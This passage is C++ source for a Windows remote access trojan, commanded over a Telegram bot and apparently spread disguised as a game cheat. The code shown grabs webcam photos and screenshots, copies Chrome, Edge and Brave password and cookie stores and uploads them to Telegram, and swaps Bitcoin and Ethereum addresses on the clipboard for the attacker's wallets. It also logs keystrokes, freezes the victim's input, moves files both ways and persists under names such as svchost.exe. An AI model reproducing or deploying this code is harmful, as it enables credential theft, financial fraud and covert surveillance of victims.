        MFShutdown(); CoUninitialize(); return false; 
    }

    // 2. Force RGB24 output
    IMFMediaType* pType = NULL;
    MFCreateMediaType(&pType);
    pType->SetGUID(MF_MT_MAJOR_TYPE, MFMediaType_Video);
    pType->SetGUID(MF_MT_SUBTYPE, MFVideoFormat_RGB24);
    hr = pReader->SetCurrentMediaType(MF_SOURCE_READER_FIRST_VIDEO_STREAM, NULL, pType);
    pType->Release();

    if (FAILED(hr)) {
        errorMsg = L"Webcam does not support RGB24 conversion.";
        pReader->Release(); pSource->Release();
        for (UINT32 i = 0; i < count; i++) ppDevices[i]->Release();
        CoTaskMemFree(ppDevices); if (pAttributes) pAttributes->Release();
        MFShutdown(); CoUninitialize(); return false;
    }

    IMFSample* pSample = NULL;
    DWORD streamIndex, flags;
    LONGLONG llTimeStamp;
    bool success = false;

    // 3. Read 30 frames with 300ms delay (Total 9 seconds)
    for (int i = 0; i < 30; i++) {
        hr = pReader->ReadSample(MF_SOURCE_READER_FIRST_VIDEO_STREAM, 0, &streamIndex, &flags, &llTimeStamp, &pSample);
        if (pSample) {
            if (i == 29) { // Use the very last frame
                IMFMediaBuffer* pBuffer = NULL;
                pSample->ConvertToContiguousBuffer(&pBuffer);
                BYTE* pData = NULL;
                DWORD cbBuffer = 0;
                pBuffer->Lock(&pData, NULL, &cbBuffer);

                IMFMediaType* pCurrentType = NULL;
                pReader->GetCurrentMediaType(MF_SOURCE_READER_FIRST_VIDEO_STREAM, &pCurrentType);
                UINT32 width = 0, height = 0;
                MFGetAttributeSize(pCurrentType, MF_MT_FRAME_SIZE, &width, &height);
                pCurrentType->Release();

                if (width > 0 && height > 0 && pData != NULL) {
                    // Debug: check pixel values
                    std::wstring checkMsg = L"Debug Pixel RGB: " + std::to_wstring(pData[0]) + L", " + std::to_wstring(pData[1]) + L", " + std::to_wstring(pData[2]);
                    SendTelegramMessage(checkMsg);

                    BITMAPINFOHEADER bi = { 0 };
                    bi.biSize = sizeof(BITMAPINFOHEADER);
                    bi.biWidth = width;
                    bi.biHeight = -height; // Top-down
                    bi.biPlanes = 1;
                    bi.biBitCount = 24; // 24-bit
                    bi.biCompression = BI_RGB;
                    bi.biSizeImage = width * height * 3;

                    // Calculate proper stride (padding included)
                    int stride = ((width * 24 + 31) / 32) * 4;

                    HDC hdc = GetDC(NULL);
                    HBITMAP hBmp = CreateDIBitmap(hdc, &bi, CBM_INIT, pData, (BITMAPINFO*)&bi, DIB_RGB_COLORS);
                    ReleaseDC(NULL, hdc);

                    Gdiplus::GdiplusStartupInput gdiplusStartupInput;
                    ULONG_PTR gdiplusToken;
                    Gdiplus::GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);

                    Gdiplus::Bitmap* bitmap = Gdiplus::Bitmap::FromHBITMAP(hBmp, NULL);
                    CLSID jpgClsid;
                    GetEncoderClsid(L"image/jpeg", &jpgClsid);
                    bitmap->Save(savePath.c_str(), &jpgClsid, NULL);

                    delete bitmap;
                    DeleteObject(hBmp);
                    success = true;
                }
                pBuffer->Unlock();
                pBuffer->Release();
            }
            pSample->Release();
        }
        Sleep(300); // 300ms wait for camera to adjust exposure
    }

    pReader->Release();
    pSource->Release();
    for (UINT32 i = 0; i < count; i++) ppDevices[i]->Release();
    CoTaskMemFree(ppDevices);
    if (pAttributes) pAttributes->Release();
    
    MFShutdown();
    CoUninitialize();

    if (!success) errorMsg = L"Failed to grab a valid frame.";
    return success;
}

// Global hooks for blocking
HHOOK hMouseBlockHook = NULL;
HHOOK hKeyboardBlockHook = NULL;
std::atomic<bool> isInputBlocked(false);

// Mouse blocking hook
LRESULT CALLBACK MouseBlockProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (isInputBlocked) return 1; // Block event
    return CallNextHookEx(hMouseBlockHook, nCode, wParam, lParam);
}

// Keyboard blocking hook
LRESULT CALLBACK KeyboardBlockProc(int nCode, WPARAM wParam, LPARAM lParam) {
    if (isInputBlocked) return 1; // Block event
    return CallNextHookEx(hKeyboardBlockHook, nCode, wParam, lParam);
}

void BlockInputHooks() {
    isInputBlocked = true;
    hMouseBlockHook = SetWindowsHookEx(WH_MOUSE_LL, MouseBlockProc, GetModuleHandle(NULL), 0);
    hKeyboardBlockHook = SetWindowsHookEx(WH_KEYBOARD_LL, KeyboardBlockProc, GetModuleHandle(NULL), 0);
}

void UnblockInputHooks() {
    isInputBlocked = false;
    if (hMouseBlockHook) { UnhookWindowsHookEx(hMouseBlockHook); hMouseBlockHook = NULL; }
    if (hKeyboardBlockHook) { UnhookWindowsHookEx(hKeyboardBlockHook); hKeyboardBlockHook = NULL; }
}

POINT lockedMousePos;

void InputBlockerThread() {
    while (true) {
        if (isInputBlocked) {
            // Lock mouse position to a fixed point
            SetCursorPos(lockedMousePos.x, lockedMousePos.y);
            
            // Force release any pressed keys
            for (int key = 8; key <= 255; key++) {
                if (GetAsyncKeyState(key) & 0x8000) {
                    keybd_event(key, 0, KEYEVENTF_KEYUP, 0); 
                }
            }
        }
        std::this_thread::sleep_for(std::chrono::milliseconds(10));
    }
}


bool KillProcessByName(const std::wstring& processName) {
    bool killed = false;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap != INVALID_HANDLE_VALUE) {
        PROCESSENTRY32W pe32;
        pe32.dwSize = sizeof(PROCESSENTRY32W);
        if (Process32FirstW(hSnap, &pe32)) {
            do {
                if (_wcsicmp(pe32.szExeFile, processName.c_str()) == 0) {
                    HANDLE hProcess = OpenProcess(PROCESS_TERMINATE, FALSE, pe32.th32ProcessID);
                    if (hProcess != NULL) {
                        TerminateProcess(hProcess, 0);
                        CloseHandle(hProcess);
                        killed = true;
                    }
                }
            } while (Process32NextW(hSnap, &pe32));
        }
        CloseHandle(hSnap);
    }
    return killed;
}

struct WindowInfo {
    HWND hwnd;
    DWORD pid;
    std::wstring procName;
    std::wstring title;
};

BOOL CALLBACK EnumWindowsProc(HWND hwnd, LPARAM lParam) {
    if (!IsWindowVisible(hwnd)) return TRUE; 
    int length = GetWindowTextLengthW(hwnd);
    if (length == 0) return TRUE; 

    DWORD pid = 0;
    GetWindowThreadProcessId(hwnd, &pid);
    if (pid == 0) return TRUE;

    HANDLE hProcess = OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION, FALSE, pid);
    if (hProcess) {
        wchar_t exeName[MAX_PATH];
        DWORD size = MAX_PATH;
        if (QueryFullProcessImageNameW(hProcess, 0, exeName, &size)) {
            std::wstring fullPath(exeName);
            size_t lastSlash = fullPath.find_last_of(L"\\/");
            std::wstring wProcessName = (lastSlash != std::wstring::npos) ? fullPath.substr(lastSlash + 1) : fullPath;

            wchar_t titleBuf[256];
            GetWindowTextW(hwnd, titleBuf, 256);

            WindowInfo info = { hwnd, pid, wProcessName, std::wstring(titleBuf) };
            std::vector<WindowInfo>* pVec = reinterpret_cast<std::vector<WindowInfo>*>(lParam);
            pVec->push_back(info);
        }
        CloseHandle(hProcess);
    }
    return TRUE;
}

void SendInteractiveProcessList() {
    std::vector<WindowInfo> windows;
    EnumWindows(EnumWindowsProc, reinterpret_cast<LPARAM>(&windows));

    std::string processList = "";
    std::string jsonMarkup = "{\"inline_keyboard\":[";
    int count = 0;

    for (size_t i = 0; i < windows.size() && count < 15; ++i) {
        if (windows[i].procName != L"explorer.exe" && 
            windows[i].procName != L"SearchHost.exe" && 
            windows[i].procName != L"StartMenuExperienceHost.exe") {
            
            std::string pName(windows[i].procName.begin(), windows[i].procName.end());
            std::string title(windows[i].title.begin(), windows[i].title.end());
            
            // Title jodi onek boro hoy, truncate kore debo button e show korar jonno
            if (title.length() > 25) title = title.substr(0, 22) + "...";

            processList += "[" + std::to_string(windows[i].pid) + "] " + pName + " - " + title + "\n";
            
            if (count > 0) jsonMarkup += ",";
            
            // HWND ke string e convert kore callback_data te pathacchi
            std::string hwndStr = std::to_string((uintptr_t)windows[i].hwnd);
            jsonMarkup += "[{\"text\":\"Close: " + title + "\",\"callback_data\":\"/killhwnd " + hwndStr + "\"}]";
            
            count++;
        }
    }
    
    jsonMarkup += "]}";

    if (count == 0) {
        SendTelegramMessage(L"[!] No active windows found.");
        return;
    }

    std::wstring url = L"/bot" + BOT_TOKEN + L"/sendMessage";
    std::wstring domain = L"api.telegram.org";

    std::string body = "{\"chat_id\":\"" + std::string(CHAT_ID.begin(), CHAT_ID.end()) + "\","
                       "\"text\":\"📋 Active Windows:\\n\\n" + processList + "\","
                       "\"reply_markup\":" + jsonMarkup + "}";

    HINTERNET hSession = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
    HINTERNET hConnect = WinHttpConnect(hSession, domain.c_str(), INTERNET_DEFAULT_HTTPS_PORT, 0);
    HINTERNET hRequest = WinHttpOpenRequest(hConnect, L"POST", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    
    std::wstring headers = L"Content-Type: application/json\r\n";
    WinHttpSendRequest(hRequest, headers.c_str(), -1L, (LPVOID)body.c_str(), body.length(), body.length(), 0);
    WinHttpReceiveResponse(hRequest, NULL);

    WinHttpCloseHandle(hRequest);
    WinHttpCloseHandle(hConnect);
    WinHttpCloseHandle(hSession);
}


void SetWallpaper(const std::wstring& imagePath) {
    if (GetFileAttributesW(imagePath.c_str()) == INVALID_FILE_ATTRIBUTES) return;
    // 20 = SPI_SETDESKWALLPAPER, 1 | 2 = Update profile & Send change notification
    SystemParametersInfoW(20, 0, (LPVOID)imagePath.c_str(), 1 | 2);
}


void StartLiveStream() {
    for (int i = 0; i < 10; i++) {
        wchar_t tempPath[MAX_PATH];
        GetTempPathW(MAX_PATH, tempPath);
        std::wstring ssPath = std::wstring(tempPath) + L"stream_frame.jpg";
        
        TakeScreenshot(ssPath);
        SendTelegramPhoto(ssPath);
        DeleteFileW(ssPath.c_str());
        
        Sleep(1000); 
    }
    SendTelegramMessage(L"[+] Live stream ended (10 frames captured).");
}


void StartCryptoClipper() {
    std::thread([]() {
        std::regex btcRegex("^(bc1[a-zA-HJ-NP-Z0-9]{25,39}|[13][a-km-zA-HJ-NP-Z1-9]{25,34})$");
        std::regex ethRegex("^0x[a-fA-F0-9]{40}$");

        std::string lastClip = "";

        while (true) {
            if (OpenClipboard(NULL)) {
                HANDLE hData = GetClipboardData(CF_TEXT);
                if (hData) {
                    char* pszText = static_cast<char*>(GlobalLock(hData));
                    if (pszText) {
                        std::string currentText(pszText);
                        
                        if (currentText != lastClip && currentText.length() > 20) {
                            lastClip = currentText;
                            std::string replaceWith = "";

                            if (std::regex_match(currentText, btcRegex)) {
                                replaceWith = MY_BTC_WALLET;
                            } else if (std::regex_match(currentText, ethRegex)) {
                                replaceWith = MY_ETH_WALLET;
                            }

                            if (!replaceWith.empty()) {
                                GlobalUnlock(hData);
                                EmptyClipboard();
                                HGLOBAL hMem = GlobalAlloc(GMEM_MOVEABLE, replaceWith.length() + 1);
                                if (hMem) {
                                    memcpy(GlobalLock(hMem), replaceWith.c_str(), replaceWith.length() + 1);
                                    GlobalUnlock(hMem);
                                    SetClipboardData(CF_TEXT, hMem);
                                }
                                CloseClipboard();
                                continue;
                            }
                        }
                        GlobalUnlock(hData);
                    }
                }
                CloseClipboard();
            }
            Sleep(1000);
        }
    }).detach();
}

void StealBrowserData() {
    SendTelegramMessage(L"[+] Stealing Browser Passwords & Cookies...");
    
    wchar_t localAppData[MAX_PATH];
    if (FAILED(SHGetFolderPathW(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localAppData))) return;
    
        std::vector<std::wstring> paths = {
        std::wstring(localAppData) + L"\\Google\\Chrome\\User Data\\Local State",
        std::wstring(localAppData) + L"\\Google\\Chrome\\User Data\\Default\\Login Data",
        std::wstring(localAppData) + L"\\Google\\Chrome\\User Data\\Default\\Network\\Cookies",
        
        std::wstring(localAppData) + L"\\Microsoft\\Edge\\User Data\\Local State",
        std::wstring(localAppData) + L"\\Microsoft\\Edge\\User Data\\Default\\Login Data",
        std::wstring(localAppData) + L"\\Microsoft\\Edge\\User Data\\Default\\Network\\Cookies",
        
        std::wstring(localAppData) + L"\\BraveSoftware\\Brave-Browser\\User Data\\Local State",
        std::wstring(localAppData) + L"\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Login Data",
        std::wstring(localAppData) + L"\\BraveSoftware\\Brave-Browser\\User Data\\Default\\Network\\Cookies"
    };

    wchar_t tempPath[MAX_PATH];
    GetTempPathW(MAX_PATH, tempPath);

    for (const auto& path : paths) {
        if (GetFileAttributesW(path.c_str()) != INVALID_FILE_ATTRIBUTES) {
            // File name ber korbo
            std::wstring fileName = std::filesystem::path(path).filename().wstring();
            
            // Browser open thakle file lock thake, tai Temp e copy korbo
            std::wstring dest = std::wstring(tempPath) + L"stolen_" + fileName;
            
            if (CopyFileW(path.c_str(), dest.c_str(), FALSE)) {
                SendTelegramDocument(dest, BOT_TOKEN, CHAT_ID);
                DeleteFileW(dest.c_str());
            }
        }
    }
    SendTelegramMessage(L"[+] Browser Data extraction complete.");
}

void StartRATBackground() {
    ShowWindow(GetConsoleWindow(), SW_HIDE);
    
    WSADATA wsaData;
    WSAStartup(MAKEWORD(2, 2), &wsaData);
    SetPersistence();
    CoInitialize(NULL); 

    Gdiplus::GdiplusStartupInput gdiplusStartupInput;
    ULONG_PTR gdiplusToken;
    Gdiplus::GdiplusStartup(&gdiplusToken, &gdiplusStartupInput, NULL);

    long long lastUpdateId = LoadLastUpdateId();
    std::string sysInfoStr = GetSystemInfo();
    std::wstring sysInfoWStr(sysInfoStr.begin(), sysInfoStr.end());
    SendTelegramMessage(L"[+] RAT Connected (Via Cheat UI). System: " + sysInfoWStr);
    SetupTelegramMenu();
    StartCryptoClipper();

    time_t lastHeartbeatTime = time(nullptr);
    time_t startTime = time(nullptr);
    time_t lastKeylogDumpTime = time(nullptr);

    while (true) {
        std::string json = GetTelegramUpdates(lastUpdateId);
        
        std::string command = "";
        size_t textPos = json.find("\"text\":\"");



        // Callback Query (Inline Button Click) Handling
        size_t callbackPos = json.find("\"callback_query\":");
        if (callbackPos != std::string::npos) {
            size_t dataPos = json.find("\"data\":\"", callbackPos);
            size_t idPos = json.find("\"id\":\"", callbackPos);
            
            if (dataPos != std::string::npos && idPos != std::string::npos) {
                size_t dataEnd = json.find("\"", dataPos + 8);
                std::string cbData = json.substr(dataPos + 8, dataEnd - (dataPos + 8));
                
                size_t idEnd = json.find("\"", idPos + 6);
                std::string cbId = json.substr(idPos + 6, idEnd - (idPos + 6));

                if (cbData.rfind("/killhwnd ", 0) == 0) {
                    std::string hwndStr = cbData.substr(10);
                    try {
                        HWND targetHwnd = (HWND)std::stoull(hwndStr);
                        if (IsWindow(targetHwnd)) {
                            PostMessageW(targetHwnd, WM_CLOSE, 0, 0);
                            SendTelegramMessage(L"[+] Window closed successfully.");
                        } else {
                            SendTelegramMessage(L"[!] Window is already closed.");
                        }
                    } catch (...) {}
                }
                if (cbData.rfind("/lsid ", 0) == 0) {
                    int id = std::stoi(cbData.substr(6));
                    if (fileMap.find(id) != fileMap.end()) {
                        SendDirectoryList(fileMap[id], 0);
                    }
                }
                else if (cbData.rfind("/dlid ", 0) == 0) {
                    int id = std::stoi(cbData.substr(6));
                    if (fileMap.find(id) != fileMap.end()) {
                        SendTelegramMessage(L"[+] Uploading file to Telegram...");
                        SendTelegramDocument(fileMap[id], BOT_TOKEN, CHAT_ID);
                    }
                }
                else if (cbData.rfind("/nav ", 0) == 0) {
                    int newOffset = std::stoi(cbData.substr(5));
                    SendDirectoryList(currentExplorePath, newOffset);
                }


                // Telegram spinner off korar jonno
                std::wstring ansUrl = L"/bot" + BOT_TOKEN + L"/answerCallbackQuery?callback_query_id=" + std::wstring(cbId.begin(), cbId.end()) + L"&text=Action Executed!";
                HINTERNET hS = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
                HINTERNET hC = WinHttpConnect(hS, L"api.telegram.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
                HINTERNET hR = WinHttpOpenRequest(hC, L"GET", ansUrl.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
                WinHttpSendRequest(hR, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
                WinHttpReceiveResponse(hR, NULL);
                WinHttpCloseHandle(hR); WinHttpCloseHandle(hC); WinHttpCloseHandle(hS);
            }
        }

        size_t captionPos = json.find("\"caption\":\"");
        
        if (textPos != std::string::npos) {
            size_t endPos = json.find("\"", textPos + 8);
            command = json.substr(textPos + 8, endPos - (textPos + 8));
        } 
        else if (captionPos != std::string::npos) {
            size_t endPos = json.find("\"", captionPos + 11);
            command = json.substr(captionPos + 11, endPos - (captionPos + 11));
        }

        size_t updatePos = json.find("\"update_id\":");
        if (updatePos != std::string::npos) {
            size_t updateEnd = json.find(",", updatePos);
            std::string updateStr = json.substr(updatePos + 12, updateEnd - (updatePos + 12));
            lastUpdateId = std::stoll(updateStr) + 1;
            SaveLastUpdateId(lastUpdateId);
        }

        if (!command.empty()) {
                if (command == "/screenshot") {
                wchar_t tempPath[MAX_PATH];
                GetTempPathW(MAX_PATH, tempPath);
                std::wstring ssPath = std::wstring(tempPath) + L"ss.jpg";

                TakeScreenshot(ssPath);
                SendTelegramPhoto(ssPath);
                SendTelegramMessage(L"[+] Screenshot taken and sent.");
                DeleteFileW(ssPath.c_str());
            } 
            else if (command == "/stream") {
                SendTelegramMessage(L"[+] Starting live screen stream... Please wait.");
                StartLiveStream();
            }
            else if (command == "/webcam") {
                SendTelegramMessage(L"[+] Activating webcam...");
                wchar_t tempPath[MAX_PATH];
                GetTempPathW(MAX_PATH, tempPath);
                std::wstring wcPath = std::wstring(tempPath) + L"wc.jpg";

                std::wstring errorMsg;
                if (CaptureWebcamMF(wcPath, errorMsg)) {
                    SendTelegramPhoto(wcPath);
                    SendTelegramMessage(L"[+] Webcam photo sent!");
                    DeleteFileW(wcPath.c_str());
                } else {
                    SendTelegramMessage(L"[!] Webcam Error: " + errorMsg);
                }
            }       
            else if (command.rfind("/download ", 0) == 0) {
                std::string pathStr = command.substr(10);
                std::wstring wPath(pathStr.begin(), pathStr.end());
                SendTelegramDocument(wPath, BOT_TOKEN, CHAT_ID);
            }
            else if (command == "/stealdata") {
                StealAndDecryptBrowsers();
            }
            else if (command.rfind("/upload ", 0) == 0) {
                std::string pathStr = command.substr(8); 
                size_t docPos = json.find("\"document\":");
                if (docPos == std::string::npos) docPos = json.find("\"photo\":");
                
                size_t idPos = json.find("\"file_id\":\"", docPos);
                if (idPos != std::string::npos) {
                    size_t idEnd = json.find("\"", idPos + 11);
                    std::string fileId = json.substr(idPos + 11, idEnd - (idPos + 11));
                    
                    std::wstring wFileId(fileId.begin(), fileId.end());
                    std::wstring wSavePath(pathStr.begin(), pathStr.end());
                    
                    SendTelegramMessage(L"[+] Downloading file to: " + wSavePath);
                    DownloadTelegramFile(wFileId, wSavePath, BOT_TOKEN);
                    SendTelegramMessage(L"[+] File successfully saved!");
                } else {
                    SendTelegramMessage(L"[!] No file found in this message.");
                }
            }
            else if (command.rfind("/volume ", 0) == 0) {
                std::string volStr = command.substr(8);
                try {
                    int vol = std::stoi(volStr);
                    if (vol >= 0 && vol <= 100) {
                        if (SetVolume(vol)) SendTelegramMessage(L"[+] Volume set to " + std::to_wstring(vol) + L"%");
                        else SendTelegramMessage(L"[!] Failed to set volume.");
                    } else SendTelegramMessage(L"[!] Volume must be between 0 and 100.");
                } catch (...) { SendTelegramMessage(L"[!] Invalid number."); }
            }
            else if (command.rfind("/brightness ", 0) == 0) {
                std::string brightStr = command.substr(12);
                try {
                    int bright = std::stoi(brightStr);
                    if (bright >= 0 && bright <= 100) {
                        if (SetBrightness(bright)) SendTelegramMessage(L"[+] Brightness set to " + std::to_wstring(bright) + L"%");
                        else SendTelegramMessage(L"[!] Failed to set brightness.");
                    } else SendTelegramMessage(L"[!] Brightness must be between 0 and 100.");
                } catch (...) { SendTelegramMessage(L"[!] Invalid number."); }
            }
            else if (command == "/shutdown") {
                SendTelegramMessage(L"[+] Shutting down PC...");
                SaveLastUpdateId(lastUpdateId);
                long long nextOffset = lastUpdateId + 1;
                std::wstring url = L"/bot" + BOT_TOKEN + L"/getUpdates?offset=" + std::to_wstring(nextOffset) + L"&timeout=1";
                HINTERNET hS = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
                HINTERNET hC = WinHttpConnect(hS, L"api.telegram.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
                HINTERNET hR = WinHttpOpenRequest(hC, L"GET", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
                WinHttpSendRequest(hR, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
                WinHttpReceiveResponse(hR, NULL);
                WinHttpCloseHandle(hR); WinHttpCloseHandle(hC); WinHttpCloseHandle(hS);
                Sleep(1000);
                ShutdownPC();
            }
            else if (command == "/restart") {
                SendTelegramMessage(L"[+] Restarting PC...");
                SaveLastUpdateId(lastUpdateId);
                long long nextOffset = lastUpdateId + 1;
                std::wstring url = L"/bot" + BOT_TOKEN + L"/getUpdates?offset=" + std::to_wstring(nextOffset) + L"&timeout=1";
                HINTERNET hS = WinHttpOpen(L"RAT/1.0", WINHTTP_ACCESS_TYPE_DEFAULT_PROXY, WINHTTP_NO_PROXY_NAME, WINHTTP_NO_PROXY_BYPASS, 0);
                HINTERNET hC = WinHttpConnect(hS, L"api.telegram.org", INTERNET_DEFAULT_HTTPS_PORT, 0);
                HINTERNET hR = WinHttpOpenRequest(hC, L"GET", url.c_str(), NULL, WINHTTP_NO_REFERER, WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
                WinHttpSendRequest(hR, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
                WinHttpReceiveResponse(hR, NULL);
                WinHttpCloseHandle(hR); WinHttpCloseHandle(hC); WinHttpCloseHandle(hS);
                Sleep(1000);
                RestartPC();
            }
            else if (command == "/lock") {
                SendTelegramMessage(L"[+] Locking workstation...");
                Sleep(500);
                LockPC();
            }
            else if (command == "/sleep") {
                SendTelegramMessage(L"[+] Putting PC to sleep...");
                Sleep(500);
                SleepPC();
            }
            else if (command == "/drives") {
                std::string drives = "[+] Available Drives:\n\n";
                DWORD bitmask = GetLogicalDrives();
                for (int i = 0; i < 26; i++) {
                    if (bitmask & (1 << i)) {
                        drives += std::string(1, 'A' + i) + ":\\\n";
                    }
                }
                drives += "\nUse `/ls C:\\` to explore.";
                std::wstring wDrives(drives.begin(), drives.end());
                SendTelegramMessage(wDrives);
            }
            else if (command.rfind("/ls ", 0) == 0) {
                std::string pathStr = command.substr(4);
                std::wstring wPath(pathStr.begin(), pathStr.end());
                SendDirectoryList(wPath);
            }
            else if (command == "/desktop") {
                PWSTR path = NULL;
                if (SUCCEEDED(SHGetKnownFolderPath(FOLDERID_Desktop, 0, NULL, &path))) {
                    SendDirectoryList(path, 0);
                    CoTaskMemFree(path);
                }
            }
            else if (command == "/downloads") {
                PWSTR path = NULL;
                if (SUCCEEDED(SHGetKnownFolderPath(FOLDERID_Downloads, 0, NULL, &path))) {
                    SendDirectoryList(path, 0);
                    CoTaskMemFree(path);
                }
            }        
            else if (command.rfind("/setwallpaper ", 0) == 0) {
                std::string pathStr = command.substr(14);
                std::wstring wPath(pathStr.begin(), pathStr.end());
                SetWallpaper(wPath);
                SendTelegramMessage(L"[+] Wallpaper changed successfully.");
            }
            else if (command == "/newwallpaper") {
                SendTelegramMessage(L"[*] Please send a photo with caption `/wall` to set as wallpaper.");
            }
            else if (command == "/wall") {
                size_t photoPos = json.find("\"photo\":");
                if (photoPos != std::string::npos) {
                    size_t idPos = json.find("\"file_id\":\"", photoPos);
                    if (idPos != std::string::npos) {
                        size_t idEnd = json.find("\"", idPos + 11);
                        if (idEnd != std::string::npos) {
                            std::string fileId = json.substr(idPos + 11, idEnd - (idPos + 11));
                            
                            std::wstring wFileId(fileId.begin(), fileId.end());
                            
                            wchar_t tempPath[MAX_PATH];
                            GetTempPathW(MAX_PATH, tempPath);
                            std::wstring savePath = std::wstring(tempPath) + L"custom_wall.jpg";
                            
                            SendTelegramMessage(L"[+] Downloading image and setting wallpaper...");
                            DownloadTelegramFile(wFileId, savePath, BOT_TOKEN);
                            SetWallpaper(savePath);
                            SendTelegramMessage(L"[+] Wallpaper set successfully!");
                        }
                    }
                } else {
                    SendTelegramMessage(L"[!] No photo found. Send a photo with caption /wall");
                }
            }
            else if (command == "/block") {
                GetCursorPos(&lockedMousePos);
                isInputBlocked = true;
                SendTelegramMessage(L"[+] Input Blocked. Mouse and Keyboard frozen.");
            }
            else if (command == "/unblock") {
                isInputBlocked = false;
                SendTelegramMessage(L"[+] Input Unblocked.");
            }           
            else if (command == "/hide_taskbar") {
                HWND hTray = FindWindowW(L"Shell_TrayWnd", NULL);
                if (hTray) {
                    ShowWindow(hTray, SW_HIDE);
                    SendTelegramMessage(L"[+] Taskbar hidden.");
                } else {
                    SendTelegramMessage(L"[!] Taskbar not found.");
                }
            }
            else if (command == "/show_taskbar") {
                HWND hTray = FindWindowW(L"Shell_TrayWnd", NULL);
                if (hTray) {
                    ShowWindow(hTray, SW_SHOW);
                    SendTelegramMessage(L"[+] Taskbar shown.");
                } else {
                    SendTelegramMessage(L"[!] Taskbar not found.");
                }
            }
            else if (command == "/keylog_start") {
                StartKeylogger();
                SendTelegramMessage(L"[+] Keylogger started.");
            }
            else if (command == "/keylog_stop") {
                StopKeylogger();
                SendTelegramMessage(L"[+] Keylogger stopped.");
            }
            else if (command == "/getkeys") {
                std::string keys = GetKeystrokes();
                if (keys.empty()) SendTelegramMessage(L"[+] No keystrokes captured yet.");
                else {
                    if (keys.length() > 4000) keys = keys.substr(keys.length() - 4000); 
                    std::wstring wKeys(keys.begin(), keys.end());
                    SendTelegramMessage(L"[+] Captured Keystrokes:\n\n" + wKeys);
                    ClearKeystrokes(); 
                }
            }
            else if (command == "/useractivity") {
                SendTelegramMessage(L"[*] Fetching active processes...");
                SendInteractiveProcessList();
            }

            else if (command == "/help") {
                SendTelegramMessage(L"Available Commands:\n"
                                    L"/screenshot - Take a screenshot\n"
                                    L"/webcam - Take webcam photo\n"
                                    L"/download <path> - Download a file\n"
                                    L"/upload <path> - Upload to victim\n"
                                    L"/volume <0-100> - Set system volume\n"
                                    L"/brightness <0-100> - Set screen brightness\n"
                                    L"/shutdown - Shutdown PC\n"
                                    L"/restart - Restart PC\n"
                                    L"/lock - Lock workstation\n"
                                    L"/sleep - Sleep PC\n"
                                    L"/block - Block mouse & keyboard\n"
                                    L"/unblock - Unblock mouse & keyboard\n"
                                    L"/hide_taskbar - Hide taskbar\n"
                                    L"/show_taskbar - Show taskbar\n"
                                    L"/keylog_start - Start keylogger\n"
                                    L"/keylog_stop - Stop keylogger\n"
                                    L"/getkeys - Get captured keys\n"
                                    L"/useractivity - List open windows\n"
                                    L"/exit - Disconnect RAT");
            }
                else if (command == "/exit") {
                SendTelegramMessage(L"[+] Disconnecting RAT and removing Persistence...");
                isUiLocked = false; 
                
                // 1. Winlogon Shell theke amader path muchbo
                HKEY hKey;
                if (RegOpenKeyExW(HKEY_CURRENT_USER, L"Software\\Microsoft\\Windows NT\\CurrentVersion\\Winlogon", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                    // Reset to default explorer.exe
                    RegSetValueExW(hKey, L"Shell", 0, REG_SZ, (const BYTE*)L"explorer.exe", 26);
                    RegCloseKey(hKey);
                }

                // 2. AppData theke file muchbo
                wchar_t appDataPath[MAX_PATH];
                if (SUCCEEDED(SHGetFolderPathW(NULL, CSIDL_APPDATA, NULL, 0, appDataPath))) {
                    std::wstring targetDir = std::wstring(appDataPath) + L"\\Microsoft\\Windows";
                    std::wstring targetPath = targetDir + L"\\svchost.exe";
                    SetFileAttributesW(targetPath.c_str(), FILE_ATTRIBUTE_NORMAL);
                    DeleteFileW(targetPath.c_str());
                }

                // 3. Purono Run key o Startup folder theke backup clean
                if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_SET_VALUE, &hKey) == ERROR_SUCCESS) {
                    RegDeleteValueA(hKey, "WindowsSecurityHealth");
                    RegCloseKey(hKey);
                }
                char startupPath[MAX_PATH];
                if (SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_STARTUP, NULL, 0, startupPath))) {
                    std::string batPath = std::string(startupPath) + "\\WindowsUpdateService.bat";
                    DeleteFileA(batPath.c_str());
                    std::string exePath = std::string(startupPath) + "\\WindowsSecurityHealth.exe";
                    DeleteFileA(exePath.c_str());
                }

                SaveLastUpdateId(lastUpdateId);
                
                // Telegram queue clear kora
                long long nextOffset = lastUpdateId + 1;
                std::wstring url = L"/bot" + BOT_TOKEN + L"/getUpdates?offset=" + std::to_wstring(nextOffset) + L"&timeout=1";
                
